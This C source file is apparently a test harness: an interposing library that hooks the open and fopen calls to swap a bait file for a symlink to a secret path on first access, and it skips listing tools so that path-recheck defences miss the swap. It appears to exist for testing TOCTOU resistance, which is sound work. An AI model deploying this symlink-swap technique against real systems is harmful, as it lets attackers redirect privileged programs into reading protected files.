/* Test harness: swap a regular bait file for a symlink on the first open
 * by a reader. Listing helpers (find, realpath, stat) are left alone so a
 * check that only looks the path up again still loses to the swap.
 *
 * BAIT_PATH and SECRET_PATH must be absolute. This is not product code.
 */
#define _GNU_SOURCE

#include <dlfcn.h>
#include <errno.h>
#include <fcntl.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/syscall.h>
#include <unistd.h>

static int (*real_open)(const char *, int, ...);
static int (*real_open64)(const char *, int, ...);
static int (*real_openat)(int, const char *, int, ...);
static int (*real_openat64)(int, const char *, int, ...);
static FILE *(*real_fopen)(const char *, const char *);
static FILE *(*real_fopen64)(const char *, const char *);
static int (*real_open_2)(const char *, int);
static int (*real_open64_2)(const char *, int);
static int (*real_openat_2)(int, const char *, int);
static int (*real_openat64_2)(int, const char *, int);

static int initializing = 1;
static int in_hook = 0;
static int swapped = 0;
static int debug = 0;
static char bait[4096];
static char secret[4096];
static int paths_ready = 0;

static int copy_env(char *dst, size_t n, const char *key) {
  const char *v = getenv(key);
  if (v == NULL || v[0] != '/') {
    return -1;
  }
  size_t len = strlen(v);
  if (len + 1 > n) {
    return -1;
  }
  memcpy(dst, v, len + 1);
  return 0;
}

static void load_paths(void) {
  if (paths_ready != 0) {
    return;
  }
  if (copy_env(bait, sizeof bait, "BAIT_PATH") != 0 ||
      copy_env(secret, sizeof secret, "SECRET_PATH") != 0) {
    paths_ready = -1;
    return;
  }
  paths_ready = 1;
}

static int is_bait(const char *path) {
  const char *base;
  const char *slash;
  size_t blen;
  size_t plen;
  if (path == NULL) {
    return 0;
  }
  load_paths();
  if (paths_ready != 1) {
    return 0;
  }
  if (strcmp(path, bait) == 0) {
    return 1;
  }
  base = strrchr(bait, '/');
  base = base == NULL ? bait : base + 1;
  blen = strlen(base);
  plen = strlen(path);
  if (plen == blen && strcmp(path, base) == 0) {
    return 1;
  }
  if (plen > blen && path[plen - blen - 1] == '/' &&
      strcmp(path + plen - blen, base) == 0) {
    return 1;
  }
  slash = strrchr(path, '/');
  if (slash != NULL && strcmp(slash + 1, base) == 0) {
    return 1;
  }
  return 0;
}

static int caller_is_checker(void) {
  char comm[64];
  ssize_t n;
  int fd;
  static const char *skip[] = {
      "find", "sort", "realpath", "stat", "lstat", "ls", "readlink", NULL};
  size_t i;
  if (real_open == NULL) {
    return 0;
  }
  fd = real_open("/proc/self/comm", O_RDONLY, 0);
  if (fd < 0) {
    return 0;
  }
  n = read(fd, comm, sizeof comm - 1);
  close(fd);
  if (n <= 0) {
    return 0;
  }
  if (comm[n - 1] == '\n') {
    n--;
  }
  comm[n] = '\0';
  for (i = 0; skip[i] != NULL; i++) {
    if (strcmp(comm, skip[i]) == 0) {
      return 1;
    }
  }
  return 0;
}

static void consider(const char *path) {
  if (debug && path != NULL) {
    dprintf(2, "toctou open %s\n", path);
  }
  if (initializing || in_hook || !is_bait(path) || swapped) {
    return;
  }
  in_hook++;
  if (!caller_is_checker()) {
    if (unlink(bait) == 0 && symlink(secret, bait) == 0) {
      swapped = 1;
    }
  }
  in_hook--;
}

__attribute__((constructor)) static void init_reals(void) {
  real_open = dlsym(RTLD_NEXT, "open");
  real_open64 = dlsym(RTLD_NEXT, "open64");
  real_openat = dlsym(RTLD_NEXT, "openat");
  real_openat64 = dlsym(RTLD_NEXT, "openat64");
  real_fopen = dlsym(RTLD_NEXT, "fopen");
  real_fopen64 = dlsym(RTLD_NEXT, "fopen64");
  real_open_2 = dlsym(RTLD_NEXT, "__open_2");
  real_open64_2 = dlsym(RTLD_NEXT, "__open64_2");
  real_openat_2 = dlsym(RTLD_NEXT, "__openat_2");
  real_openat64_2 = dlsym(RTLD_NEXT, "__openat64_2");
  debug = getenv("TOCTOU_DEBUG") != NULL;
  initializing = 0;
}

int __open_2(const char *path, int flags) {
  consider(path);
  if (real_open_2 == NULL) {
    return (int)syscall(SYS_openat, AT_FDCWD, path, flags, 0);
  }
  return real_open_2(path, flags);
}

int __open64_2(const char *path, int flags) {
  consider(path);
  if (real_open64_2 == NULL) {
    return (int)syscall(SYS_openat, AT_FDCWD, path, flags, 0);
  }
  return real_open64_2(path, flags);
}

int __openat_2(int dirfd, const char *path, int flags) {
  consider(path);
  if (real_openat_2 == NULL) {
    return (int)syscall(SYS_openat, dirfd, path, flags, 0);
  }
  return real_openat_2(dirfd, path, flags);
}

int __openat64_2(int dirfd, const char *path, int flags) {
  consider(path);
  if (real_openat64_2 == NULL) {
    return (int)syscall(SYS_openat, dirfd, path, flags, 0);
  }
  return real_openat64_2(dirfd, path, flags);
}

static mode_t mode_arg(int flags, va_list ap) {
  if (flags & O_CREAT) {
    return (mode_t)va_arg(ap, int);
  }
  return 0;
}

int open(const char *path, int flags, ...) {
  va_list ap;
  mode_t mode;
  va_start(ap, flags);
  mode = mode_arg(flags, ap);
  va_end(ap);
  consider(path);
  if (real_open == NULL) {
    return (int)syscall(SYS_openat, AT_FDCWD, path, flags, mode);
  }
  return real_open(path, flags, mode);
}

int open64(const char *path, int flags, ...) {
  va_list ap;
  mode_t mode;
  va_start(ap, flags);
  mode = mode_arg(flags, ap);
  va_end(ap);
  consider(path);
  if (real_open64 == NULL) {
    return (int)syscall(SYS_openat, AT_FDCWD, path, flags, mode);
  }
  return real_open64(path, flags, mode);
}

int openat(int dirfd, const char *path, int flags, ...) {
  va_list ap;
  mode_t mode;
  va_start(ap, flags);
  mode = mode_arg(flags, ap);
  va_end(ap);
  consider(path);
  if (real_openat == NULL) {
    return (int)syscall(SYS_openat, dirfd, path, flags, mode);
  }
  return real_openat(dirfd, path, flags, mode);
}

int openat64(int dirfd, const char *path, int flags, ...) {
  va_list ap;
  mode_t mode;
  va_start(ap, flags);
  mode = mode_arg(flags, ap);
  va_end(ap);
  consider(path);
  if (real_openat64 == NULL) {
    return (int)syscall(SYS_openat, dirfd, path, flags, mode);
  }
  return real_openat64(dirfd, path, flags, mode);
}

FILE *fopen(const char *path, const char *mode) {
  consider(path);
  if (real_fopen == NULL) {
    errno = ENOSYS;
    return NULL;
  }
  return real_fopen(path, mode);
}

FILE *fopen64(const char *path, const char *mode) {
  consider(path);
  if (real_fopen64 == NULL) {
    errno = ENOSYS;
    return NULL;
  }
  return real_fopen64(path, mode);
}
